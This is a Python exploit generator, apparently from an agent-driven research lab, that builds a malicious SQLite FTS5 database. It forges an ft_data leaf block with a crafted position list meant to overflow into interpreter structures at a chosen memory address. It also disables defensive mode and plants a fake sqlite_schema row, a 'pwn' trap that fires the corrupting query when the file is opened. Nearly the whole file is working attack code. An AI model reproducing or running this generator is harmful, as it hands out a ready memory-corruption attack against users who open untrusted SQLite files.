#!/usr/bin/env python3
"""gen.py <out.db> <cli> [--db 0xADDR] [--ncol N] [--p1 4] [--twice]
          [--halt] [--naive]

Generalized copy of agents/apple-frame/tools/gen.py (wave 32): builds the
forged FTS5 database for the apple-frame lab with a SQLite 3.53.0 CLI <cli>
and a Mem.db target chosen on the command line (default 0x600000000000,
the old fixed lab mmap).  The frame comes from tools/model.py (canonical
varint constraint generalized to any 8-byte pointer that parses as a
canonical FTS5 output stream).

1. base DB: FTS5 table ft(N columns, detail=column), one row 'apple', then
   ft_data block id BASE+1 replaced by the forged leaf whose poslist is
   the input chunk built by model.py (output stream S = 2048 o, Apple
   geometry: 1024 out + 1024 over the aOp/apCsr/aVar block).
2. <out.db>_vac.db: copy + view pwn + forged sqlite_schema row running
   CREATE TABLE IF NOT EXISTS pwn AS <SELECT> (same smuggling as
   agents/aop-0112); <SELECT> is two MATCH on UNION ALL.
"""
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import model  # noqa: E402

BASE = 137438953472  # 0x2000000000: FTS5_SEGMENT_ROWID(segid=1, pgno=0) base


def sql_varint(v):
    return model.putvarint_signed(v)


def leaf_block(poslist):
    npos = len(poslist)
    nsz = npos * 2
    body = b"\x06" + b"\x30apple" + b"\x01" + sql_varint(nsz) + poslist
    szleaf = 4 + len(body)
    block = szleaf.to_bytes(4, "big") + body + b"\x04"
    return block


def col_names(ncol):
    """Short, case-insensitively unique FTS5 column names (1-2 chars).
    The wave-32 generator produced 'ft' at n=177, colliding with the FTS5
    hidden column named after the table ('ft') -> 'vtable constructor
    failed'.  Exclude ft/rank/rowid."""
    forbidden = {"ft", "rank", "rowid"}
    names = [c for c in "abcdefghijklmnopqrstuvwxyz_"]
    k = 0
    while len(names) < ncol:
        if k < 676:
            nm = chr(ord("a") + k // 26) + chr(ord("a") + k % 26)
        else:
            j = k - 676
            nm = "a" + chr(ord("a") + j // 676) + chr(ord("a") + (j // 26) % 26) + chr(ord("a") + j % 26)
        k += 1
        if nm in forbidden or nm in names:
            continue
        names.append(nm)
    return names[:ncol]


def colset_clause(C, names):
    return "{" + " ".join(names[i] for i in sorted(C)) + "}"


def match_select(C, names, twice=False):
    m = "ft MATCH '%s : apple'" % colset_clause(C, names)
    sel = "SELECT rowid FROM ft WHERE " + m
    if twice:
        sel += " UNION ALL SELECT rowid FROM ft WHERE ft MATCH 'apple'"
    return sel


def build(db, cli, db_addr=model.FAKE_DB, ncol=model.NCOL, p1=2, twice=False,
          verbose=True, mode="int", naive=False, db1=None):
    d = model.design(fake_db=db_addr, p1_val=p1, mode=mode, naive=naive,
                     ncol=ncol, db1=db1)
    C = d["C"]
    inp = d["input"]
    assert max(C) < ncol, (max(C), ncol)
    assert len(inp) <= 1016, len(inp)
    block = leaf_block(inp)
    cols = col_names(ncol)
    assert len(cols) == ncol
    sel = match_select(C, cols, twice)
    create = "CREATE VIRTUAL TABLE ft USING fts5(%s, detail=column);" % ", ".join(cols)
    ins = "INSERT INTO ft VALUES(%s);" % ", ".join(["'apple'"] * ncol)
    if os.path.exists(db):
        os.remove(db)
    sql = "\n".join([
        ".bail off",
        ".open '%s'" % db,
        ".dbconfig defensive off",
        create,
        ins,
        "UPDATE ft_data SET block = X'%s' WHERE id = %d;" % (block.hex(), BASE + 1),
    ]) + "\n"
    r = subprocess.run([cli], input=sql, text=True, capture_output=True)
    if r.returncode != 0:
        raise RuntimeError("build base rc=%d: %s %s" % (r.returncode, r.stdout[-300:], r.stderr[-300:]))
    r = subprocess.run([cli, db, "SELECT length(block) FROM ft_data WHERE id=%d;" % (BASE + 1)],
                       text=True, capture_output=True)
    if r.stdout.strip() != str(len(block)):
        raise RuntimeError("block check failed: %r %r" % (r.stdout, r.stderr))
    vac = db + "_vac.db"
    shutil.copyfile(db, vac)
    trap = "\n".join([
        ".dbconfig defensive off",
        "CREATE VIEW pwn AS SELECT 1 AS z;",
        "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES("
        "'table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS %s');"
        % sel.replace("'", "''"),
        "PRAGMA writable_schema=RESET;",
    ]) + "\n"
    r = subprocess.run([cli, vac], input=trap, text=True, capture_output=True)
    if verbose:
        print("gen: %s (%d o) + %s ; db=%#x ncol=%d ; poslist=%d o ; leaf=%d o ; "
              "C=%d cols (max c%d) ; a=%d v0=%d ; select=%d o"
              % (db, os.path.getsize(db), vac, db_addr, ncol, len(inp), len(block),
                 len(C), max(C), d["a"], d["v0"], len(sel)))
        if r.returncode != 0 or r.stderr.strip():
            print("trap rc=%d stderr=%s" % (r.returncode, r.stderr.strip()[:300]))
    return {"db": db, "vac": vac, "design": d, "C": C, "input": inp,
            "block": block, "select": sel, "names": cols, "db_addr": db_addr,
            "ncol": ncol, "select_len": len(sel)}


if __name__ == "__main__":
    out = sys.argv[1]
    cli = sys.argv[2]
    db_addr = model.FAKE_DB
    ncol = model.NCOL
    p1 = 2
    db1 = None
    args = sys.argv[3:]
    i = 0
    while i < len(args):
        a = args[i]
        if a == "--db":
            db_addr = int(args[i + 1], 0); i += 2
        elif a == "--ncol":
            ncol = int(args[i + 1]); i += 2
        elif a == "--p1":
            p1 = int(args[i + 1]); i += 2
        elif a == "--db1":
            db1 = int(args[i + 1], 0); i += 2
        else:
            i += 1
    resc = build(out, cli, db_addr=db_addr, ncol=ncol, p1=p1,
                 twice="--twice" in sys.argv,
                 mode="halt" if "--halt" in sys.argv else "int",
                 naive="--naive" in sys.argv, db1=db1)
    print("select:", resc["select"][:100], "...")
